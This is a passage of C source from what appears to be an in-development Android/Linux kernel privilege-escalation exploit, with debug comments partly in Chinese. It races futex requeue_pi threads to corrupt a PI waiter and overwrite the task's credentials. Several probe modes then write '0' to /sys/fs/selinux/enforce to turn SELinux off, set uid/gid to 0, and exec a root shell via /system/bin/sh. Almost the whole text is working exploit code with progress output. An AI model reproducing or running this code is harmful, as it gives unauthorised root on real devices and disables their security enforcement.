    {   /* ★2406: g_probe 路径里 g_task 默认是 init_task（本机未映射）⇒ 必须换成 g_cur */
        const char *_tc = getenv("G12_TASK_FROM_CUR");
        if (_tc && _tc[0] && g_cur) { g_task = g_cur;
            printf("[fix] g_task := g_cur = 0x%llx\n", (unsigned long long)g_task); }
    }
    printf("[+] pc=0x%llx target=0x%llx fake_lock=0x%llx task=0x%llx\n",
           (unsigned long long)g_pc, (unsigned long long)g_right,
           (unsigned long long)g_lock, (unsigned long long)g_task);
    printf("[+] stamp offsets: pc=0x%x right=0x%x left=0x%x task=0x%x lock=0x%x prio=0x%x\n",
           STAMP_OFF(W_PC), STAMP_OFF(W_RIGHT), STAMP_OFF(W_LEFT),
           STAMP_OFF(W_TASK), STAMP_OFF(W_LOCK), STAMP_OFF(W_PRIO));

    pthread_create(&thH, NULL, h_thr, NULL);
    pthread_create(&thT1, NULL, t1_thr, NULL);
    pthread_create(&thT2, NULL, t2_thr, NULL);

    pthread_create(&thHB, NULL, hb_thr, NULL);

    waitv(&g_h_locked);
    waitv(&g_w_owns_bf);
    waitv(&g_w_owns_m2);

    g_t2_go = 1;
    __sync_synchronize();
    waitv(&g_t2_owns_m1);
    ms(120);

    g_t1_go = 1;
    __sync_synchronize();
    ms(150);
    g_h_unlock = 1;
    __sync_synchronize();
    if (!waitms(&g_t1_owns_l, 3000)) { printf("[!] T1 did not take L\n"); return 1; }
    ms(150);
    waitv(&g_t1_blocked_m1);
    ms(250);
    printf("[+] stage1 ready: T1 owns L, T2 owns M1, W owns M2/Bf\n");

    mark("stage1-ready");

    g_w_queued = 1;
    __sync_synchronize();
    ms(250);
    printf("[dbg] L=%d(0x%x) M1=%d M2=%d Bf=%d tids T1=%d T2=%d W=%d\n",
           g_fs->L, (unsigned)g_fs->L, g_fs->M1, g_fs->M2, g_fs->Bf, g_tid_t1, g_tid_t2, g_tid_w);
    printf("[dbg] state T1=%c T2=%c W=%c  T1_done=%d T1_ret=%d  W_returned=%d W_ret=%d\n",
           state_of(g_tid_t1), state_of(g_tid_t2), state_of(g_tid_w),
           g_t1_done, g_t1_ret, g_w_returned, g_w_ret);
    r1 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    printf("[+] requeue#1 = %d (%s)%s\n", r1, r1 ? strerror(-r1) : "ok",
           r1 == -EDEADLK ? "  <<< dangling waiter" : "");
    if (r1 != -EDEADLK) { ms(300); return 1; }

    g_fs->L = 0;
    __sync_synchronize();
    ms(50);
    r2 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    printf("[+] requeue#2 = %d (%s)\n", r2, r2 ? strerror(-r2) : "ok");
    if (!waitms(&g_w_returned, 3000)) { printf("[!] W did not return\n"); ms(1000); return 2; }
    printf("[+] W returned ret=%d, now spinning in userspace\n", g_w_ret);

    mark("stage2-requeue2");

    /* T2's timed wait must expire so that W has no pi waiters left */
    if (!waitms(&g_t2_done, T2_TIMEOUT_MS + 3000)) {
        printf("[!] T2 did not time out\n");
        return 2;
    }
    printf("[+] T2 left M2 wait, ret=%d (%s) -> W's pi_waiters empty\n",
           g_t2_ret, g_t2_ret ? strerror(-g_t2_ret) : "ok");

    mark("t2-gone");
    g_stamp_go = 1;
    __sync_synchronize();
    if (!waitms(&g_w_stamped, 3000)) { printf("[!] W did not stamp\n"); return 2; }
    printf("[+] W stamped waiter, setsockopt ret=%d\n", g_stamp_ret);
    mark("stamped");

    /* raise H_B's priority: allowed here, RLIMIT_NICE=40 */
    {
        int r = setpriority(PRIO_PROCESS, (id_t)g_tid_hb, getenv("G12_HB_NICE") ? atoi(getenv("G12_HB_NICE")) : -10);
        printf("[+] setpriority(H_B,-10) = %d errno=%d\n", r, errno);
    }

    /* 2168: 不改 waiter->prio（msg_name 窗口差 8 字节够不到），改为**改 W 的 nice**
     * 让 task->prio != waiter->prio ⇒ 链里 equal=false ⇒ requeue 成立 */
    { const char *_wn = getenv("G12_W_NICE");
      if (_wn && _wn[0]) {
          int _n = (int)strtol(_wn, NULL, 0);
          int _r = setpriority(PRIO_PROCESS, (id_t)g_tid_w, _n);
          char _b[64]; snprintf(_b, sizeof _b, "w_nice=%d ret=%d errno=%d", _n, _r, errno); mark(_b);
      } }
    meas_stop();
    mark("pre-trigger");
    if (g_probe == 22 || g_probe == 23 || g_probe == 24) {
        pthread_t thP;
        prog_open();
        pthread_create(&thP, NULL, prog_thr, NULL);
        ms(120);
    }
    if (g_probe == 8 || g_probe == 11 || g_probe == 17 || g_probe == 19) {
        pthread_t thLOG;
        pthread_create(&thLOG, NULL, logger_thr, NULL);
        /* say it before the trigger: from here on main makes no syscall at all */
        printf("[+] main spinning, logger thread reports\n");
    }
    g_hb_go = 1;
    __sync_synchronize();
    if (g_probe == 22 || g_probe == 23 || g_probe == 24 || g_probe == 25 || g_probe == 26) {
        /* the last value visible to the watcher is the last syscall that made it */
        mark("L0");
        {
            /* userspace-only delay so the trigger has certainly completed */
            unsigned long d; volatile unsigned long k = 0;
            for (d = 0; d < 40000000UL; d++) k += d;
        }
        mark("L1");
        if (g_prog) g_prog[0] = 'S';
        if (g_probe == 22) {
            syscall(__NR_getpid);
            if (g_prog) g_prog[0] = 'p';
            syscall(__NR_getuid);
            if (g_prog) g_prog[0] = 'u';
            syscall(__NR_gettid);
            if (g_prog) g_prog[0] = 't';
            syscall(__NR_nanosleep, &(struct timespec){0, 1000000}, NULL);
            if (g_prog) g_prog[0] = 'n';
            syscall(__NR_write, 1, "W", 1);
            if (g_prog) g_prog[0] = 'w';
            {
                int fd = syscall(__NR_openat, AT_FDCWD, "/proc/self/status", O_RDONLY, 0);
                if (g_prog) g_prog[0] = 'o';
                if ((long)fd >= 0) syscall(__NR_close, fd);
            }
            if (g_prog) g_prog[0] = 'c';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 26) {
            /* We are uid 0 with full caps but in the kernel domain, so file
             * writes are denied by SELinux.  If the kernel domain may still
             * write selinuxfs, this flips the whole system to permissive and
             * makes every later step possible. */
            int fd = syscall(__NR_openat, AT_FDCWD, "/sys/fs/selinux/enforce", O_WRONLY, 0);
            if (fd >= 0) {
                syscall(__NR_write, fd, "0", 1);
                syscall(__NR_close, fd);
            }
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 25) {
            /* commit_creds() has BUG_ON(task->cred != real_cred): fork() gives
             * the child a fresh cred that is both real_cred and cred, copied
             * from the swapped one, so the child may exec without tripping it. */
            long pid;
            mark("L2");
            write(1, "[25] pre-fork\n", 14);
            pid = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
            if (pid == 0) {
                static char *const av[] = { "sh", "-c",
                    "id; echo ---; cat /proc/self/attr/current; echo ---; grep -E 'Uid|Gid|CapEff' /proc/self/status",
                    NULL };
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                mark("C1");
                write(1, "[25] child alive\n", 17);
                {
                    long e = syscall(__NR_execve, "/system/bin/sh", av, ep);
                    char cb[48];
                    snprintf(cb, sizeof(cb), "C2 exec=%ld errno=%d", e, errno);
                    mark(cb);
                }
                write(1, "[25] exec failed\n", 18);
            } else {
                char b[64];
                int n;
                snprintf(b, sizeof(b), "L3 pid=%ld errno=%d", pid, errno);
                mark(b);
                n = snprintf(b, sizeof(b), "[25] fork pid=%ld\n", pid);
                write(1, b, n);
            }
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 24) {
            /* commit_creds() also fixes real_cred and the gid garbage */
            syscall(__NR_setresgid, 0, 0, 0);
            if (g_prog) g_prog[0] = 'g';
            syscall(__NR_setresuid, 0, 0, 0);
            if (g_prog) g_prog[0] = 'U';
            {
                long r = syscall(__NR_setuid, 0);
                (void)r;
            }
            if (g_prog) g_prog[0] = 'V';
            {
                static char *const av[] = { "sh", "-c",
                    "id; echo ---; cat /proc/self/attr/current; echo ---; cat /proc/self/status | grep -E 'Uid|Gid'",
                    NULL };
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                syscall(__NR_execve, "/system/bin/sh", av, ep);
            }
            if (g_prog) g_prog[0] = 'X';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else {
            static char *const av[] = { "sh", "-c",
                "id; echo ---; cat /proc/self/attr/current; echo ---; cat /proc/self/status | grep -E 'Uid|Gid'",
                NULL };
            static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
            syscall(__NR_execve, "/system/bin/sh", av, ep);
            if (g_prog) g_prog[0] = 'X';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        }
    }
    if (g_probe == 8 || g_probe == 11 || g_probe == 17 || g_probe == 19) {
        volatile unsigned long sink = 0;
        for (;;) { unsigned long i; for (i = 0; i < 1000000UL; i++) sink += i; }
    }
    if (g_probe == 7) {
        /* no syscall at all after the write: isolates "the cred value is
         * broken" from "some syscall path is unhappy with it" */
        volatile unsigned long sink = 0;
        char b[96];
        unsigned long i;
        for (i = 0; i < 4000000UL; i++) sink += i;
        snprintf(b, sizeof(b), "spin done euid=%d sink=%lu",
                 (int)geteuid(), (unsigned long)sink);
        mark(b);
        printf("[+] %s\n", b);
    } else {
        /* fine-grained survival marks: a panic before the check leaves the
         * last tick here, which tells us whether main or H_B died. */
        char b[96];
        int i;
        for (i = 0; i < 16; i++) {
            ms(10);
            if (g_probe == 0) { snprintf(b, sizeof(b), "t+%dms", (i + 1) * 10); mark(b); }
        }
    }
    if (!waitms(&g_hb_started, 1000)) printf("[!] H_B not started\n");
    {   /* ★2397: 等 H_B 真正跑完（原代码只等 started，导致 hb_done 永远是 0） */
        int _wd = waitms(&g_hb_done, 4000);
        printf("[+] hb_wait done=%d ret=%d (waited%d)\n", g_hb_done, g_hb_ret, _wd);
    }
    if (getenv("G12_EXEC_AFTER")) {   /* ★2454: cred 写成后立刻 exec 一个 root 拥有的二进制 */
        static char *const _av[] = { "/system/bin/sh", "-c",
            "id; echo EXEC_OK; cat /proc/self/attr/current", NULL };
        static char *const _ep[] = { "PATH=/sbin:/system/bin:/system/xbin", NULL };
        syscall(__NR_execve, "/system/bin/sh", _av, _ep);
        write(1, "[exec-after] execve failed\n", 27);
    }
    {
        /* record the outcome before anything else can go wrong */
        char b[128];
        snprintf(b, sizeof(b), "post-trigger uid=%d euid=%d gid=%d hb_ret=%d hb_done=%d",
                 (int)getuid(), (int)geteuid(), (int)getgid(), g_hb_ret, g_hb_done);
        mark(b);
        printf("[+] %s\n", b);
    }

    if (g_probe == 1 || g_probe == 9 || g_probe == 10 || g_probe == 12 || g_probe == 13) {
        char b[64];
        char m[160];
        int fd;
        ssize_t rn = -1;
        if (g_probe == 1) {
            fd = open("/sys/fs/selinux/enforce", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[probe] selinux enforce = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "probe-enforce=%s", rn > 0 ? b : "?\n");
        } else if (g_probe == 10) {
            fd = open("/proc/sys/kernel/randomize_va_space", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[collat] randomize_va_space = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "collat-rndva=%s", rn > 0 ? b : "?\n");
        } else {
            fd = open("/proc/sys/kernel/perf_event_paranoid", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[zero] perf_event_paranoid = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "zero-paranoid=%s", rn > 0 ? b : "?\n");
        }
        mark(m);
        ms(200);
        return 0;
    }

    mark("after-write");
    if (getenv("G12_ASHMEM_TEST")) {          /* ★A163: 若 ashmem_misc.fops 已被改成 waiter，这里必崩 */
        int afd = open("/dev/ashmem", O_RDWR);
        printf("[ashmem] open=%d errno=%d\n", afd, errno); fflush(stdout);
        if (afd >= 0) {
            char cb[8]; ssize_t rr2 = read(afd, cb, 1);
            printf("[ashmem] read=%ld errno=%d\n", (long)rr2, errno); fflush(stdout);
        }
    }
    {
        /* probe modes do not touch cred: show the process name so that a
         * collateral write into task_struct+0x7f0 (comm) is visible */
        char nm[17];
        memset(nm, 0, sizeof(nm));
        if (syscall(__NR_prctl, 15 /*PR_GET_NAME*/, nm) == 0) {
            char hx[64];
            int k;
            char *o = hx;
            for (k = 0; k < 8; k++) o += sprintf(o, "%02x", (unsigned char)nm[k]);
            *o = 0;
            printf("[+] comm=%s hex=%s\n", nm, hx);
        }
    }
    show_ids("after write");
    if (geteuid() == 0 || getuid() == 0) {
        printf("[+] cred write landed, we are root\n");
        if (setresgid(0, 0, 0) < 0) printf("[!] setresgid: %s\n", strerror(errno));
        if (setresuid(0, 0, 0) < 0) printf("[!] setresuid: %s\n", strerror(errno));
        show_ids("after setresuid");
        fflush(stdout);
        execl("/system/bin/sh", "sh", (char *)0);
        perror("execl sh");
        return 0;
    }
    printf("[-] no root, cred was not replaced\n");
    ms(200);
    return 3;

    if (getenv("G12_HOLD")) {   /* ★A593: cred 被换成假 cred 后任何 exit 都会 exit_creds → put_cred(假) 崩；
                                 * 必须永不退出，给外部 /proc 观察留窗口 */
        for (;;) { long _k; for (_k = 0; _k < 2000000; _k++) __asm__ __volatile__("yield" ::: "memory"); }
    }
}
